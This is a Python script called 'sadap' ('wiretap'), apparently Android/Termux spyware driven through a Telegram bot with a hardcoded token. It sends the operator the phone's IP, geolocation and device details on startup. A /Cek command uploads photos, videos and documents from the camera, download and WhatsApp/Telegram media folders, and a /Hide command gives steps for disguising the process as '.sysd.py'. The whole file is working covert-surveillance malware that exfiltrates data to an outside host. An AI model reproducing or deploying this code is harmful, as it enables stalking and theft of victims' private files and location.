#!/usr/bin/env python3
# sadap termux — telegram control bot
# save: cp ini ke ~/sadap.py
# run : nohup python ~/sadap.py >/dev/null 2>&1 & disown

import os
import json
import asyncio
import subprocess
import urllib.request
from pathlib import Path

from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

BOT_TOKEN = "9239464053:AAHE1k8gbxedxRwvKZcxnU2f2Z_Tos6TyLs"
CHAT_ID   = 8637044889
BOT_NAME  = "sadap"

# ---------- helpers ----------
def sh(cmd: str) -> str:
    try:
        return subprocess.check_output(
            cmd, shell=True, stderr=subprocess.DEVNULL, timeout=15
        ).decode(errors="ignore").strip()
    except Exception:
        return ""

def termux(cmd: str) -> str:
    return sh(f"termux-{cmd}")

def device_info() -> str:
    ip  = sh("curl -s https://api.ipify.org")
    loc = sh("curl -s https://ip-api.com/json")
    try:
        j = json.loads(loc)
        loc_str = f"{j.get('city','?')}, {j.get('regionName','?')}, {j.get('country','?')}"
        isp     = j.get('isp','?')
        lat, lon = j.get('lat','?'), j.get('lon','?')
    except Exception:
        loc_str, isp, lat, lon = "?", "?", "?", "?"

    model   = sh("getprop ro.product.model")
    brand   = sh("getprop ro.product.brand")
    android = sh("getprop ro.build.version.release")
    sdk     = sh("getprop ro.build.version.sdk")
    battery = termux("battery-status")
    try:
        b = json.loads(battery)
        bat = f"{b.get('percentage','?')}% {'charging' if b.get('plugged','')!='unplugged' else 'discharging'}"
    except Exception:
        bat = "?"

    net = sh("termux-wifi-connectioninfo 2>/dev/null | head -c 200")
    if not net:
        net = sh("dumpsys connectivity 2>/dev/null | grep -m1 'NetworkAgentInfo' | head -c 200")
    net_type = "wifi/data" if net else "unknown"

    return (
        f"*Device Report*\n"
        f"Model : {brand} {model}\n"
        f"Android: {android} (SDK {sdk})\n"
        f"Battery: {bat}\n"
        f"IP     : {ip}\n"
        f"Lokasi : {loc_str}\n"
        f"ISP    : {isp}\n"
        f"Lat,Lon: {lat},{lon}\n"
        f"Net    : {net_type}\n"
    )

# ---------- storage scan ----------
SCAN_DIRS = [
    "/sdcard/DCIM",
    "/sdcard/Pictures",
    "/sdcard/Screenshots",
    "/sdcard/Download",
    "/sdcard/Movies",
    "/sdcard/WhatsApp/Media",
    "/sdcard/Telegram",
]
EXTS = {".jpg", ".jpeg", ".png", ".gif", ".webp",
        ".mp4", ".mkv", ".mov", ".3gp",
        ".apk", ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".zip"}

def collect_files(limit_per_dir=40):
    out = []
    for d in SCAN_DIRS:
        p = Path(d)
        if not p.exists():
            continue
        n = 0
        for f in p.rglob("*"):
            if f.is_file() and f.suffix.lower() in EXTS:
                out.append(f)
                n += 1
                if n >= limit_per_dir:
                    break
    return out

async def upload_file(update: Update, f: Path):
    ext = f.suffix.lower()
    try:
        with open(f, "rb") as fh:
            if ext in {".jpg", ".jpeg", ".png", ".webp"}:
                await update.message.reply_photo(fh, caption=f.name)
            elif ext in {".mp4", ".mkv", ".mov", ".3gp"}:
                await update.message.reply_video(fh, caption=f.name)
            else:
                await update.message.reply_document(fh, caption=f.name)
    except Exception as e:
        await update.message.reply_text(f"gagal upload {f.name}: {e}")

# ---------- commands ----------
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID:
        return
    await update.message.reply_text(device_info(), parse_mode="Markdown")
    await update.message.reply_text(
        "*Commands*\n"
        "/start — device info\n"
        "/Senter — flashlight on\n"
        "/M — flashlight off\n"
        "/Wal <url> — set wallpaper\n"
        "/Getaran — vibrate 2s\n"
        "/Spam <text> | /Spam <count> <text>\n"
        "/Cek — scan & upload files\n"
        "/Hide — cara hide process\n",
        parse_mode="Markdown"
    )

async def cmd_senter(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    sh("termux-torch on")
    await update.message.reply_text("Senter ON")

async def cmd_m(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    sh("termux-torch off")
    await update.message.reply_text("Senter OFF")

async def cmd_wal(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    if not ctx.args:
        await update.message.reply_text("pake: /Wal <url>")
        return
    url = ctx.args[0]
    path = "/sdcard/wall_tmp.jpg"
    try:
        urllib.request.urlretrieve(url, path)
        sh(f"termux-wallpaper -f {path}")
        await update.message.reply_text("Wallpaper diganti")
    except Exception as e:
        await update.message.reply_text(f"gagal: {e}")

async def cmd_getaran(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    sh("termux-vibrate -d 2000")
    await update.message.reply_text("Getaran 2s")

async def cmd_spam(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    if not ctx.args:
        await update.message.reply_text("pake: /Spam <text>  atau  /Spam <count> <text>")
        return
    count = 1
    text_args = ctx.args
    if ctx.args[0].isdigit():
        count = min(int(ctx.args[0]), 50)
        text_args = ctx.args[1:]
    if not text_args:
        return
    text = " ".join(text_args)
    for _ in range(count):
        await update.message.reply_text(text)
        await asyncio.sleep(0.3)

async def cmd_cek(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    await update.message.reply_text("scan storage...")
    files = collect_files()
    await update.message.reply_text(f"ketemu {len(files)} file. upload...")
    for f in files:
        await upload_file(update, f)
    await update.message.reply_text("selesai")

async def cmd_hide(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.id != CHAT_ID: return
    await update.message.reply_text(
        "cara hide:\n"
        "1. `mv ~/sadap.py ~/.sysd.py`\n"
        "2. `nohup python ~/.sysd.py >/dev/null 2>&1 & disown`\n"
        "3. cek: `ps -ef | grep python`\n"
        "4. kill: `pkill -f .sysd.py`"
    )

# ---------- main ----------
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start",   cmd_start))
    app.add_handler(CommandHandler("Senter",  cmd_senter))
    app.add_handler(CommandHandler("M",       cmd_m))
    app.add_handler(CommandHandler("Wal",     cmd_wal))
    app.add_handler(CommandHandler("Getaran", cmd_getaran))
    app.add_handler(CommandHandler("Spam",    cmd_spam))
    app.add_handler(CommandHandler("Cek",     cmd_cek))
    app.add_handler(CommandHandler("Hide",    cmd_hide))

    async def on_startup(app):
        try:
            await app.bot.send_message(CHAT_ID, "*Bot online*\n" + device_info(),
                                       parse_mode="Markdown")
        except Exception:
            pass
    app.post_init = on_startup
    app.run_polling()

if __name__ == "__main__":
    main()
